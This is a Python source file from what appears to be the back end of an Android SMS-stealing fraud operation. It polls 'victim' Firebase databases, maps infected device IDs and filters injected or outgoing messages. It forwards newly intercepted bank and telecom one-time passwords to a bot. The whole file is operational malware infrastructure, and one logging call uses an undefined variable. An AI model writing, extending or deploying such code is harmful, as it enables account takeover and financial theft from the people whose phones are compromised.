"""Poll victim Firebase for new SMS and push into bot (Astik-style)."""

from __future__ import annotations

import asyncio
import json
import logging
import re
from datetime import datetime, timedelta, timezone
from typing import Any

import httpx

from app.config import get_settings
from app.database import Device, MonitorProfile, SessionLocal
from app.firebase_client import _fetch_json, firebase_root_url, get_poll_workers
from app.services import get_active_device, get_monitor_profile, save_sms

logger = logging.getLogger(__name__)

POLL_INTERVAL_SEC = 0.4
POLL_FETCH_TIMEOUT_SEC = 1.2
SNAPSHOT_TIMEOUT_SEC = 5.0


def _otp_poll_interval() -> float:
    return max(0.08, get_settings().otp_poll_interval_sec)


def _otp_poll_timeout() -> float:
    return max(0.30, get_settings().otp_poll_timeout_sec)

MONITORING_START_SNAPSHOT_SEC = 4.0
MAX_POLL_PATHS_FALLBACK = 8
POLL_PROFILE_CONCURRENCY = 1
HOT_POLL_MAX_PATHS = 4
SMS_PARENT_PATHS = ("clients", "client", "devices", "device", "users", "phones")
SMS_CHILD_PATHS = (
    "sms",
    "messages",
    "smsList",
    "inbox",
    "sms_inbox",
    "Sms",
    "SMS",
    "msg",
    "log",
    "logs",
    "history",
)
SENDER_FIELDS = (
    "sender",
    "from",
    "address",
    "phone",
    "number",
    "fromNumber",
    "from_number",
    "fromAddress",
    "senderId",
    "sender_id",
)
BODY_FIELDS = (
    "message",
    "body",
    "text",
    "content",
    "msg",
    "sms",
    "smsBody",
    "smsText",
    "sms_text",
    "messageBody",
    "msgText",
    "msgBody",
    "smsMessage",
    "otp",
    "code",
)
SINGLETON_SMS_SUFFIXES = (
    "/lastSms",
    "/last_sms",
    "/latest_sms",
    "/otp",
    "/lastMessage",
    "/webhookEvent/receiveSms",
    "/webhookEvent/incomingSms",
    "/webhookEvent/newSms",
    "/webhookEvent/smsIn",
)
TIME_FIELDS = (
    "time",
    "date",
    "dateTime",
    "timestamp",
    "ts",
    "received_at",
    "created_at",
    "createdAt",
    "smsTime",
    "receivedDate",
    "createdDate",
)
RECENT_MESSAGES_LIMIT = 12
PANEL_POLL_RECENT = 35
MAX_OTP_DELIVER_PER_POLL = 8
_MESSAGES_DEVICE_PATH_RE = re.compile(r"^messages/[^/]+$")
SEEN_META_KEY = "firebase_sms_seen"
BASELINE_META_KEY = "firebase_sms_baseline"
BASELINE_AT_META_KEY = "firebase_sms_baseline_at"
MESSAGES_HIGH_WATER_META = "firebase_messages_high_water"
MESSAGES_POLL_ID_META = "firebase_messages_poll_id"
HW_INIT_DONE_META = "firebase_hw_init_done"
FROZEN_PANEL_KEYS_META = "firebase_frozen_panel_keys"
INITIAL_FROZEN_META = "firebase_initial_frozen_keys"
FROZEN_CHUNK_COUNT_META = "firebase_frozen_chunk_count"
FROZEN_CHUNK_PREFIX = "firebase_frozen_chunk_"
FROZEN_CHUNK_SIZE = 800
SMS_PATHS_META_KEY = "firebase_sms_paths"
MAX_SEEN_KEYS = 20000
MAX_CACHED_SMS_PATHS = 50
BODY_DATE_RE = re.compile(
    r"\b(\d{1,2})[-/](\d{1,2})[-/](\d{2,4})(?:\s*(?:\||-)\s*\d{1,2}:\d{2}\s*(?:am|pm)?|\s+\d{1,2}:\d{2})?\b",
    re.I,
)
OUTGOING_QUEUE_BODY_RE = re.compile(r"^\d{10,15}\n.+\n\d+$", re.S)
OUTGOING_LOG_MARKERS = (
    "intercepted outgoing",
    "zygisk",
    "outgoing sms",
)


def _device_ids(device: Device) -> list[str]:
    ids: list[str] = []
    meta = _meta_dict(device)
    poll_id = str(meta.get(MESSAGES_POLL_ID_META) or "").strip()
    if poll_id:
        ids.append(poll_id)
    if device.name:
        ids.append(device.name.strip())
    if device.firebase_key:
        leaf = device.firebase_key.strip("/").split("/")[-1]
        if leaf and leaf not in ids:
            ids.append(leaf)
    unique: list[str] = []
    seen: set[str] = set()
    for item in ids:
        key = item.strip()
        if key and key not in seen:
            seen.add(key)
            unique.append(key)
    return unique


def _save_messages_poll_id(device: Device, poll_id: str, db) -> str:
    poll_id = (poll_id or "").strip()
    if not poll_id:
        return poll_id
    meta = _meta_dict(device)
    if meta.get(MESSAGES_POLL_ID_META) != poll_id:
        meta[MESSAGES_POLL_ID_META] = poll_id
        _save_meta(device, meta)
        if db is not None:
            db.commit()
    return poll_id


def _messages_poll_id(device: Device) -> str:
    meta = _meta_dict(device)
    return str(meta.get(MESSAGES_POLL_ID_META) or device.name or "").strip()


async def resolve_panel_messages_device_id(
    root: str,
    device: Device,
    timeout: float,
) -> str:
    """Map /a id -> real messages/{key} on panel (short vs 64-char hash)."""
    from app.firebase_client import device_id_matches

    cached = _messages_poll_id(device)
    if cached:
        shallow = await _fetch_messages_shallow_keys(root, cached, timeout)
        if shallow:
            return cached

    candidates = sorted(_device_ids(device), key=len, reverse=True)
    for did in candidates:
        shallow = await _fetch_messages_shallow_keys(root, did, timeout)
        if shallow:
            return did
        records = await _fetch_path_records(root, f"messages/{did}", timeout)
        if records:
            return did

    queries = [q.strip().lower() for q in candidates if q.strip()]
    if not queries:
        return device.name.strip() if device.name else ""

    try:
        data = await _fetch_json(f"{root}/messages.json?shallow=true", timeout=timeout)
    except httpx.HTTPError:
        return candidates[0]

    if not isinstance(data, dict):
        return candidates[0]

    best_key = ""
    best_score = -1
    for key in data.keys():
        if key.lower() in {"clients", "client", "devices", "device"}:
            continue
        kl = key.lower()
        for query in queries:
            score = 0
            if kl == query:
                score = 10_000
            elif device_id_matches(query, kl):
                score = 8_000
            elif len(query) >= 8 and (query in kl or kl in query):
                score = 5_000 + min(len(query), len(kl))
            elif kl.endswith(query) or query.endswith(kl):
                score = 3_000
            if score > best_score:
                best_score = score
                best_key = key

    if best_key:
        return best_key
    return candidates[0]


async def lock_device_firebase_messages_id(
    db,
    profile: MonitorProfile,
    device: Device,
    *,
    timeout: float = 2.5,
) -> str:
    """
    On /a or /startmonitor: bind device to the real Firebase messages/{id} once.
    Later polls reuse this ID — no re-scan each cycle.
    """
    from app.firebase_client import normalize_firebase_url

    from app.firebase_sync import resolve_firebase_url

    firebase_url = (
        normalize_firebase_url(device.firebase_source_url)
        if device.firebase_source_url
        else resolve_firebase_url(profile, device)
    )
    if not firebase_url:
        return _messages_poll_id(device) or (device.name or "")

    root = firebase_root_url(firebase_url)
    poll_id = await resolve_panel_messages_device_id(root, device, timeout)
    if not poll_id:
        return _messages_poll_id(device) or (device.name or "")

    poll_id = _save_messages_poll_id(device, poll_id, db)
    if not device.firebase_source_url:
        device.firebase_source_url = firebase_url

    if poll_id != (device.name or ""):
        old_name = device.name
        device.name = poll_id[:128]
        if device.firebase_key:
            parts = device.firebase_key.strip("/").split("/")
            if len(parts) >= 2 and parts[-1] == old_name:
                device.firebase_key = f"{parts[0]}/{poll_id}"
        logger.info(
            "Firebase pull ID locked device was=%s now=%s url=%s",
            old_name,
            poll_id,
            normalized,
        )

    db.commit()
    db.refresh(device)
    return poll_id


def _resolve_device_firebase_url(profile: MonitorProfile, device: Device) -> str | None:
    """Per-device panel URL (stable) — device.firebase_source_url wins over profile."""
    from app.firebase_client import normalize_firebase_url
    from app.firebase_sync import get_profile_firebase_url, resolve_firebase_url

    url = resolve_firebase_url(profile, device)
    if url:
        return normalize_firebase_url(url)
    if device.firebase_source_url:
        return normalize_firebase_url(device.firebase_source_url)
    profile_url = get_profile_firebase_url(profile)
    if profile_url:
        return profile_url
    return None


def _meta_dict(device: Device) -> dict[str, Any]:
    if not device.device_meta:
        return {}
    try:
        data = json.loads(device.device_meta)
        return data if isinstance(data, dict) else {}
    except (json.JSONDecodeError, TypeError):
        return {}


def _save_meta(device: Device, meta: dict[str, Any]) -> None:
    from sqlalchemy.orm.attributes import flag_modified

    device.device_meta = json.dumps(meta)
    flag_modified(device, "device_meta")


def get_seen_sms_keys(device: Device) -> set[str]:
    meta = _meta_dict(device)
    seen = meta.get(SEEN_META_KEY) or []
    if isinstance(seen, list):
        return {str(item) for item in seen}
    return set()


def mark_sms_keys_seen(device: Device, keys: set[str]) -> None:
    if not keys:
        return
    meta = _meta_dict(device)
    seen = list(get_seen_sms_keys(device) | keys)
    if len(seen) > MAX_SEEN_KEYS:
        seen = seen[-MAX_SEEN_KEYS:]
    meta[SEEN_META_KEY] = seen
    _save_meta(device, meta)


def get_baseline_sms_keys(device: Device) -> set[str]:
    meta = _meta_dict(device)
    baseline = meta.get(BASELINE_META_KEY) or []
    if isinstance(baseline, list):
        return {str(item) for item in baseline}
    return set()


def get_frozen_panel_keys(device: Device) -> set[str]:
    meta = _meta_dict(device)
    frozen = meta.get(FROZEN_PANEL_KEYS_META) or []
    if isinstance(frozen, list):
        return {str(item) for item in frozen}
    return set()


def _clear_frozen_chunks(meta: dict[str, Any]) -> None:
    count = int(meta.get(FROZEN_CHUNK_COUNT_META) or 0)
    for idx in range(count):
        meta.pop(f"{FROZEN_CHUNK_PREFIX}{idx}", None)
    meta.pop(FROZEN_CHUNK_COUNT_META, None)
    meta.pop(INITIAL_FROZEN_META, None)
    meta.pop(FROZEN_PANEL_KEYS_META, None)


def _save_initial_frozen_leaves(device: Device, leaves: set[str]) -> None:
    """Persist start-of-monitor inbox leaf ids (chunked — large inboxes)."""
    ordered = sorted(str(leaf) for leaf in leaves if leaf)
    meta = _meta_dict(device)
    _clear_frozen_chunks(meta)
    if not ordered:
        _save_meta(device, meta)
        return
    for idx in range(0, len(ordered), FROZEN_CHUNK_SIZE):
        chunk = ordered[idx : idx + FROZEN_CHUNK_SIZE]
        meta[f"{FROZEN_CHUNK_PREFIX}{idx // FROZEN_CHUNK_SIZE}"] = chunk
    meta[FROZEN_CHUNK_COUNT_META] = (len(ordered) + FROZEN_CHUNK_SIZE - 1) // FROZEN_CHUNK_SIZE
    meta["firebase_initial_frozen_count"] = len(ordered)
    _save_meta(device, meta)


def clear_profile_inbox_freeze(profile: MonitorProfile | None) -> None:
    if profile is not None:
        profile.inbox_frozen_json = None


def get_profile_inbox_frozen(profile: MonitorProfile | None) -> set[str]:
    if profile is None:
        return set()
    raw = profile.inbox_frozen_json
    if not raw:
        return set()
    try:
        data = json.loads(raw)
        if isinstance(data, list):
            return {str(item) for item in data}
    except (json.JSONDecodeError, TypeError):
        return set()
    return set()


def save_profile_inbox_freeze(profile: MonitorProfile, leaves: set[str], db) -> None:
    ordered = sorted(str(leaf) for leaf in leaves if leaf)
    profile.inbox_frozen_json = json.dumps(ordered)
    if db is not None:
        db.commit()


def _session_inbox_frozen(device: Device, profile: MonitorProfile | None) -> set[str]:
    frozen = get_profile_inbox_frozen(profile)
    if frozen:
        return frozen
    return get_initial_frozen_keys(device)


def get_initial_frozen_keys(device: Device) -> set[str]:
    """Immutable snapshot at /startmonitor — leaf ids only."""
    meta = _meta_dict(device)
    count = int(meta.get(FROZEN_CHUNK_COUNT_META) or 0)
    if count > 0:
        keys: set[str] = set()
        for idx in range(count):
            part = meta.get(f"{FROZEN_CHUNK_PREFIX}{idx}") or []
            if isinstance(part, list):
                keys.update(str(item) for item in part)
        return keys
    raw = meta.get(INITIAL_FROZEN_META) or meta.get(FROZEN_PANEL_KEYS_META) or []
    if isinstance(raw, list):
        return {str(item) for item in raw}
    return set()


def _panel_row_frozen(
    record: dict[str, Any],
    device: Device,
    profile: MonitorProfile | None = None,
) -> bool:
    frozen = _session_inbox_frozen(device, profile)
    if not frozen:
        return False
    firebase_key = str(record.get("firebase_key") or "")
    if firebase_key and firebase_key in frozen:
        return True
    if firebase_key:
        leaf = firebase_key.rsplit("/", 1)[-1]
        if leaf and leaf in frozen:
            return True
    push_id = _message_push_id(record)
    if push_id is not None and str(push_id) in frozen:
        return True
    if _record_dedup_key(record) in frozen:
        return True
    return False


def _set_baseline_sms_keys(device: Device, keys: set[str], started_at: datetime | None) -> None:
    meta = _meta_dict(device)
    meta[BASELINE_META_KEY] = list(keys)
    meta[SEEN_META_KEY] = list(keys)
    if started_at:
        meta[BASELINE_AT_META_KEY] = _started_iso(started_at)
    _save_meta(device, meta)


def _started_iso(started_at: datetime | None) -> str | None:
    if not started_at:
        return None
    if started_at.tzinfo is None:
        started_at = started_at.replace(tzinfo=timezone.utc)
    return started_at.replace(microsecond=0).isoformat()


def baseline_ready(device: Device, profile: MonitorProfile) -> bool:
    started = _started_iso(profile.started_at)
    if not started:
        return False
    meta = _meta_dict(device)
    return meta.get(BASELINE_AT_META_KEY) == started


def clear_sms_baseline(device: Device) -> None:
    meta = _meta_dict(device)
    meta.pop(BASELINE_META_KEY, None)
    meta.pop(BASELINE_AT_META_KEY, None)
    meta.pop(SEEN_META_KEY, None)
    meta.pop(MESSAGES_HIGH_WATER_META, None)
    meta.pop(HW_INIT_DONE_META, None)
    meta.pop(MESSAGES_POLL_ID_META, None)
    meta = _meta_dict(device)
    _clear_frozen_chunks(meta)
    meta.pop("firebase_initial_frozen_count", None)
    _save_meta(device, meta)


def _message_push_id(record: dict[str, Any]) -> int | None:
    raw_id = record.get("push_id") if record.get("push_id") is not None else record.get("id")
    if raw_id is not None:
        try:
            return int(raw_id)
        except (TypeError, ValueError):
            pass
    firebase_key = str(record.get("firebase_key") or "")
    if not firebase_key.startswith("messages/"):
        return None
    leaf = firebase_key.rsplit("/", 1)[-1]
    try:
        return int(leaf)
    except ValueError:
        return None


def _is_incoming_sms_record(record: dict[str, Any]) -> bool:
    sender = str(record.get("sender") or "")
    body = str(record.get("message") or "")
    if not body.strip():
        return False
    if _is_poll_noise_record(sender, body) or _is_outgoing_firebase_log(sender, body):
        return False
    return True


# Inject queue keys (e.g. 20261126201917357551) are much larger than panel SMS ids.
_INJECT_STYLE_KEY_MIN = 10**17
# Chrome panel android SMS row ids (~1.79e12) — not time-ordered; never use max() as high-water.
_PANEL_SYNTHETIC_KEY_MIN = 10**12


def _is_synthetic_panel_key(push_id: int | None) -> bool:
    return push_id is not None and push_id >= _PANEL_SYNTHETIC_KEY_MIN


def _is_plausible_incoming_push_id(push_id: int) -> bool:
    """Real inbox serial ids — not Chrome rows, inject keys, or panel placeholders."""
    if push_id <= 0:
        return False
    if _is_synthetic_panel_key(push_id) or push_id >= _INJECT_STYLE_KEY_MIN:
        return False
    # Placeholder / sentinel keys seen on some panels (logged as hw=99999999999).
    if push_id >= 1_000_000_000:
        return False
    return True


def _max_incoming_push_id(records: list[dict[str, Any]]) -> int:
    """All devices: high-water from YONO/bank/Jio SMS only — never CHACHA/inject keys."""
    ids: list[int] = []
    for record in records:
        if not _is_incoming_sms_record(record):
            continue
        push_id = _message_push_id(record)
        if push_id is None or not _is_plausible_incoming_push_id(push_id):
            continue
        ids.append(push_id)
    return max(ids) if ids else 0


def _monitoring_started_at(profile: MonitorProfile) -> datetime | None:
    started = profile.started_at
    if not started:
        return None
    if started.tzinfo is None:
        return started.replace(tzinfo=timezone.utc)
    return started.astimezone(timezone.utc)


def _sms_after_monitoring_start(record: dict[str, Any], profile: MonitorProfile) -> bool:
    """Panel SMS with dateTime / body date — keys are not time-ordered."""
    started = _monitoring_started_at(profile)
    if not started:
        return True
    grace = started - timedelta(seconds=45)
    received_at = record.get("received_at")
    if received_at:
        if received_at.tzinfo is None:
            received_at = received_at.replace(tzinfo=timezone.utc)
        return received_at >= grace
    body = str(record.get("message") or "")
    body_date = _parse_body_date(body)
    if body_date:
        if body_date.tzinfo is None:
            body_date = body_date.replace(tzinfo=timezone.utc)
        return body_date >= grace
    return False


async def _repair_inflated_high_water_mark(
    device: Device,
    root: str,
    device_id: str,
    db,
) -> None:
    """One-shot fix when old baseline used max(all keys) — applies to every device automatically."""
    if get_frozen_panel_keys(device):
        return
    hw = _messages_high_water(device)
    if hw < _PANEL_SYNTHETIC_KEY_MIN:
        return
    records = await _fetch_path_records(
        root,
        f"messages/{device_id}",
        _otp_poll_timeout(),
    )
    incoming_hw = _max_incoming_push_id(records)
    if not incoming_hw or incoming_hw >= hw:
        return
    meta = _meta_dict(device)
    meta[MESSAGES_HIGH_WATER_META] = incoming_hw
    _save_meta(device, meta)
    db.commit()
    logger.info(
        "Repaired incoming high_water device=%s was=%s now=%s (all devices rule)",
        device_id,
        hw,
        incoming_hw,
    )


def _messages_high_water(device: Device) -> int:
    meta = _meta_dict(device)
    raw = meta.get(MESSAGES_HIGH_WATER_META)
    try:
        return int(raw or 0)
    except (TypeError, ValueError):
        return 0


def _is_new_after_high_water(record: dict[str, Any], device: Device) -> bool:
    push_id = _message_push_id(record)
    if push_id is None:
        return False
    return push_id > _messages_high_water(device)


def _record_is_new(record: dict[str, Any], device: Device) -> bool:
    push_id = _message_push_id(record)
    if push_id is not None:
        return push_id > _messages_high_water(device)
    dedup_key = _record_dedup_key(record)
    seen = get_seen_sms_keys(device) | get_baseline_sms_keys(device)
    return dedup_key not in seen


def _set_baseline_high_water(
    device: Device,
    high_water: int,
    started_at: datetime | None,
) -> None:
    meta = _meta_dict(device)
    meta[MESSAGES_HIGH_WATER_META] = int(high_water)
    meta[BASELINE_META_KEY] = []
    meta[SEEN_META_KEY] = []
    if started_at:
        meta[BASELINE_AT_META_KEY] = _started_iso(started_at)
    _save_meta(device, meta)


def _bump_messages_high_water(device: Device, push_id: int) -> None:
    if push_id <= _messages_high_water(device):
        return
    if push_id >= _INJECT_STYLE_KEY_MIN or _is_synthetic_panel_key(push_id):
        return
    meta = _meta_dict(device)
    meta[MESSAGES_HIGH_WATER_META] = push_id
    _save_meta(device, meta)


def _inbox_row_identities(record: dict[str, Any]) -> set[str]:
    ids: set[str] = {_record_dedup_key(record)}
    fk = str(record.get("firebase_key") or "")
    if fk:
        ids.add(fk)
        ids.add(fk.rsplit("/", 1)[-1])
    pid = _message_push_id(record)
    if pid is not None:
        ids.add(str(pid))
    sender = str(record.get("sender") or "")
    body = str(record.get("message") or "")
    ids.add(_content_dedup_key(sender, body))
    return ids


def _mark_row_seen(device: Device, record: dict[str, Any], db) -> None:
    mark_sms_keys_seen(device, _inbox_row_identities(record))
    db.commit()


def _should_deliver_otp_record(
    record: dict[str, Any],
    device: Device,
    profile: MonitorProfile | None = None,
) -> bool:
    """Purana = initial freeze snapshot; naya = key not in that set (bot-sms-poll deliver)."""
    if not _meta_dict(device).get(HW_INIT_DONE_META) and not get_profile_inbox_frozen(profile):
        return False
    if not _is_incoming_sms_record(record):
        return False
    if _panel_row_frozen(record, device, profile):
        return False
    seen = get_seen_sms_keys(device)
    if _record_dedup_key(record) in seen:
        return False
    sender = str(record.get("sender") or "")
    body = str(record.get("message") or "")
    if _content_dedup_key(sender, body) in seen:
        return False

    firebase_key = str(record.get("firebase_key") or "")
    push_id = _message_push_id(record)
    hw = _messages_high_water(device)
    if push_id is None:
        return bool(firebase_key)
    if _is_synthetic_panel_key(push_id):
        return True
    return push_id > hw


def _parse_body_date(text: str) -> datetime | None:
    raw = (text or "").strip()
    comma_match = re.search(
        r"\b(\d{1,2})[-/](\d{1,2})[-/](\d{2,4})\s*,\s*(\d{1,2}):(\d{2})\s*(am|pm)?\b",
        raw,
        re.I,
    )
    if comma_match:
        day, month, year = (
            int(comma_match.group(1)),
            int(comma_match.group(2)),
            int(comma_match.group(3)),
        )
        if year < 100:
            year += 2000
        hour, minute = int(comma_match.group(4)), int(comma_match.group(5))
        ampm = (comma_match.group(6) or "").lower()
        if ampm == "pm" and hour < 12:
            hour += 12
        if ampm == "am" and hour == 12:
            hour = 0
        try:
            return datetime(year, month, day, hour, minute, tzinfo=timezone.utc)
        except ValueError:
            return None

    panel_match = re.search(
        r"\b(\d{1,2})[-/](\d{1,2})[-/](\d{2,4})\s*(?:\||-)\s*(\d{1,2}):(\d{2})\s*(am|pm)?\b",
        raw,
        re.I,
    )
    if panel_match:
        day, month, year = (
            int(panel_match.group(1)),
            int(panel_match.group(2)),
            int(panel_match.group(3)),
        )
        if year < 100:
            year += 2000
        hour, minute = int(panel_match.group(4)), int(panel_match.group(5))
        ampm = (panel_match.group(6) or "").lower()
        if ampm == "pm" and hour < 12:
            hour += 12
        if ampm == "am" and hour == 12:
            hour = 0
        try:
            return datetime(year, month, day, hour, minute, tzinfo=timezone.utc)
        except ValueError:
            return None

    match = BODY_DATE_RE.search(raw)
    if not match:
        return None
    day, month, year = int(match.group(1)), int(match.group(2)), int(match.group(3))
    if year < 100:
        year += 2000
    try:
        return datetime(year, month, day, tzinfo=timezone.utc)
    except ValueError:
        return None


def _is_singleton_sms_path(firebase_key: str) -> bool:
    key = (firebase_key or "").rstrip("/")
    return any(key.endswith(suffix) for suffix in SINGLETON_SMS_SUFFIXES)


def _record_dedup_key(record: dict[str, Any]) -> str:
    """lastSms/otp nodes reuse the same key — dedupe by sender+body."""
    firebase_key = str(record.get("firebase_key") or "")
    if _is_singleton_sms_path(firebase_key):
        sender = str(record.get("sender") or "")
        message = str(record.get("message") or "")
        return f"{firebase_key}|{sender}|{message}"
    return firebase_key


def _content_dedup_key(sender: str, body: str) -> str:
    s = (sender or "").strip().upper()
    text = (body or "").strip()
    if len(text) > 280:
        text = text[:280]
    return f"content|{s}|{text}"


def _is_sms_list_path(firebase_key: str) -> bool:
    """Push-id SMS under sms/SMS/bank/messages — use seen-set, not timestamp."""
    key = (firebase_key or "").lower()
    if key.startswith("messages/"):
        return True
    return any(
        token in key
        for token in (
            "/sms/",
            "/smslist/",
            "/messages/",
            "/inbox/",
            "/bank/",
            "/banksms/",
        )
    )


def _is_old_for_monitoring(record: dict[str, Any], profile: MonitorProfile) -> bool:
    """Skip Firebase backlog — only SMS at/after monitoring start."""
    firebase_key = str(record.get("firebase_key") or "")
    if _is_singleton_sms_path(firebase_key):
        return False
    if _is_sms_list_path(firebase_key):
        return False

    started = profile.started_at
    if not started:
        return False

    if started.tzinfo is None:
        started = started.replace(tzinfo=timezone.utc)

    received_at = record.get("received_at")
    if received_at:
        if received_at.tzinfo is None:
            received_at = received_at.replace(tzinfo=timezone.utc)
        return received_at < started

    body_date = _parse_body_date(record.get("message", ""))
    if body_date:
        return body_date < started

    # New Firebase key without timestamp — treat as live SMS after monitoring start.
    return False


def _is_outgoing_firebase_log(sender: str, body: str) -> bool:
    sender_l = (sender or "").lower()
    body_l = (body or "").lower()
    if any(marker in sender_l for marker in OUTGOING_LOG_MARKERS):
        return True
    if any(marker in body_l for marker in OUTGOING_LOG_MARKERS):
        return True
    return False


def _first_field(data: dict, names: tuple[str, ...]) -> str | None:
    for name in names:
        value = data.get(name)
        if value is None:
            continue
        text = str(value).strip()
        if text and text.lower() not in {"null", "none", "n/a"}:
            return text
    return None


def _parse_timestamp(raw: Any) -> datetime | None:
    if raw is None:
        return None
    if isinstance(raw, (int, float)):
        ts = float(raw)
        if ts > 1_000_000_000_000:
            ts /= 1000.0
        try:
            return datetime.fromtimestamp(ts, tz=timezone.utc)
        except (OSError, OverflowError, ValueError):
            return None
    text = str(raw).strip()
    if not text:
        return None
    if text.isdigit():
        return _parse_timestamp(int(text))
    parsed = _parse_body_date(text)
    if parsed and ("|" in text or re.search(r"\d{1,2}:\d{2}", text)):
        return parsed
    try:
        normalized = text.replace("Z", "+00:00")
        return datetime.fromisoformat(normalized).astimezone(timezone.utc)
    except ValueError:
        return _parse_body_date(text)


def _is_inject_queue_entry(value: dict[str, Any]) -> bool:
    """Skip Virtus APK inject/outgoing queue nodes under messages/{id}/."""
    if "injected" in value:
        return True
    sender = _first_field(value, SENDER_FIELDS) or ""
    if sender == "__OUT__":
        return True
    body = _first_field(value, BODY_FIELDS) or ""
    if OUTGOING_QUEUE_BODY_RE.match(body.strip()):
        return True
    return False


def _is_channel_outgoing_webhook(value: dict[str, Any]) -> bool:
    """Skip tgtoken/webhookEvent/sendSms outbound (channel auto-token)."""
    if "isSended" in value:
        return True
    to_val = str(value.get("to") or "").strip()
    from_val = str(value.get("from") or "").strip()
    if not to_val or len(re.sub(r"\D", "", to_val)) < 10:
        return False
    # Outbound channel uses SIM slot 0/1/2 in "from". Real senders (AD-ZEPTON-S) are incoming OTP.
    if from_val in {"0", "1", "2"}:
        return True
    return False


POLL_NOISE_BODIES = frozenset(
    {
        "pong",
        "ping",
        "hyy",
        "hi",
        "ok",
        "test",
        "hello",
        "null",
        "undefined",
    }
)


def _is_poll_noise_record(sender: str, message: str) -> bool:
    from app.device_ui import STARTUP_TEST_MESSAGE

    sender_l = (sender or "").strip().lower()
    body = (message or "").strip()
    body_l = body.lower()

    if sender_l in {"__out__", "unknown"} and OUTGOING_QUEUE_BODY_RE.match(body):
        return True
    if sender_l == "__out__":
        return True
    if body_l in POLL_NOISE_BODIES:
        return True
    if body_l == STARTUP_TEST_MESSAGE.lower():
        return True
    if sender_l in {"astik", "baby"} and body_l == STARTUP_TEST_MESSAGE.lower():
        return True
    if "astik test ok" in body_l and "module alive" in body_l:
        return True
    if sender_l == "unknown" and len(body) <= 3 and not re.search(r"\d", body):
        return True
    return False


def _parse_panel_sms_string(text: str) -> tuple[str, str]:
    """Chrome panel sometimes stores SMS as 'SENDER | date | body'."""
    raw = (text or "").strip()
    if not raw:
        return "Unknown", raw
    parts = [part.strip() for part in raw.split("|")]
    if len(parts) >= 3 and re.match(r"^[A-Z0-9-]{3,}$", parts[0], re.I):
        sender = parts[0]
        body = "|".join(parts[2:]).strip() if len(parts) > 2 else parts[-1]
        return sender, body or raw
    return "Unknown", raw


def _parse_sms_entry(firebase_key: str, value: Any) -> dict[str, Any] | None:
    if not isinstance(value, dict):
        return None

    if _is_inject_queue_entry(value):
        return None
    if _is_channel_outgoing_webhook(value):
        return None
    msg_type = str(value.get("type") or "").strip().lower()
    if msg_type == "outgoing":
        return None

    sender = _first_field(value, SENDER_FIELDS)
    if sender in {"0", "1", "2"} and value.get("to"):
        return None
    body = _first_field(value, BODY_FIELDS)

    nested = value.get("lastSms") or value.get("last_sms") or value.get("sms")
    if isinstance(nested, dict):
        sender = sender or _first_field(nested, SENDER_FIELDS)
        body = body or _first_field(nested, BODY_FIELDS)

    if not body:
        for field in ("otp", "code", "data"):
            raw = value.get(field)
            if raw is not None and str(raw).strip():
                body = str(raw).strip()
                break
        if isinstance(nested, dict) and not body:
            for field in ("otp", "code", "data"):
                raw = nested.get(field)
                if raw is not None and str(raw).strip():
                    body = str(raw).strip()
                    break

    if not body:
        return None
    if not sender:
        sender = "Unknown"

    received_at = None
    for field in TIME_FIELDS:
        if field in value:
            received_at = _parse_timestamp(value.get(field))
            if received_at:
                break
        if isinstance(nested, dict) and field in nested:
            received_at = _parse_timestamp(nested.get(field))
            if received_at:
                break

    push_id: int | None = None
    for raw in (value.get("id"), value.get("push_id"), value.get("key")):
        if raw is None:
            continue
        try:
            push_id = int(raw)
            break
        except (TypeError, ValueError):
            continue

    return {
        "firebase_key": firebase_key,
        "sender": sender,
        "message": body,
        "received_at": received_at,
        "push_id": push_id,
    }


_SKIP_SMS_NODE_KEYS = frozenset(
    {
        "config",
        "meta",
        "device",
        "sim",
        "battery",
        "online",
        "last_seen",
        "model",
        "name",
        "phone",
        "phone_number",
        "mobile",
        "carrier",
        "carrier1",
        "carrier2",
        "sim1",
        "sim2",
        "phone2",
        "status",
        "monitoring",
        "commands",
        "outgoing",
    }
)


def _extract_sms_records(path: str, value: Any) -> list[dict[str, Any]]:
    records: list[dict[str, Any]] = []
    if isinstance(value, list):
        for index, item in enumerate(value):
            if isinstance(item, dict):
                parsed = _parse_sms_entry(f"{path}/{index}", item)
                if parsed:
                    records.append(parsed)
        return records

    if isinstance(value, str):
        text = value.strip()
        if text and not _is_poll_noise_record("Unknown", text):
            records.append(
                {
                    "firebase_key": path,
                    "sender": "Unknown",
                    "message": text,
                    "received_at": None,
                }
            )
        return records

    if not isinstance(value, dict):
        return records

    direct = _parse_sms_entry(path, value)
    if direct:
        records.append(direct)

    for child_key, child_val in value.items():
        if child_key.startswith("num-"):
            continue
        if child_key in _SKIP_SMS_NODE_KEYS:
            continue
        child_path = f"{path}/{child_key}"
        if isinstance(child_val, dict):
            nested = child_val.get("lastSms") or child_val.get("last_sms") or child_val.get("sms")
            if isinstance(nested, dict):
                parsed = _parse_sms_entry(f"{child_path}/lastSms", nested)
                if parsed:
                    records.append(parsed)
            records.extend(_extract_sms_records(child_path, child_val))
        elif isinstance(child_val, list):
            records.extend(_extract_sms_records(child_path, child_val))
        elif isinstance(child_val, str):
            if child_key in SENDER_FIELDS or child_key in BODY_FIELDS or child_key in TIME_FIELDS:
                continue
            if _first_field(value, SENDER_FIELDS) and _first_field(value, BODY_FIELDS):
                continue
            text = child_val.strip()
            if text and not _is_poll_noise_record("Unknown", text):
                sender, body = _parse_panel_sms_string(text)
                records.append(
                    {
                        "firebase_key": child_path,
                        "sender": sender,
                        "message": body,
                        "received_at": _parse_body_date(text) or _parse_body_date(body),
                    }
                )
    return records


async def _fetch_messages_high_water(root: str, device_id: str, timeout: float) -> int:
    """Latest incoming SMS push-id — ignore inject/__OUT__ keys (mix with panel ids)."""
    records = await _fetch_path_records(root, f"messages/{device_id}", timeout)
    incoming_hw = _max_incoming_push_id(records)
    if incoming_hw:
        return incoming_hw
    url = f"{root}/messages/{device_id}.json?orderBy=%22%24key%22&limitToLast=8"
    try:
        data = await _fetch_json(url, timeout=timeout)
    except httpx.HTTPError:
        return 0
    if not isinstance(data, dict) or not data:
        return 0
    prefix = f"messages/{device_id}"
    parsed: list[dict[str, Any]] = []
    for key, val in data.items():
        if isinstance(val, dict):
            rec = _parse_sms_entry(f"{prefix}/{key}", val)
            if rec:
                parsed.append(rec)
    return _max_incoming_push_id(parsed)


async def _fetch_messages_shallow_keys(root: str, device_id: str, timeout: float) -> set[str]:
    """All message push-ids — lightweight baseline for Chrome panel messages/{id}."""
    url = f"{root}/messages/{device_id}.json?shallow=true"
    try:
        data = await _fetch_json(url, timeout=timeout)
    except httpx.HTTPError:
        return set()
    if not isinstance(data, dict):
        return set()
    prefix = f"messages/{device_id}"
    return {f"{prefix}/{key}" for key in data.keys()}


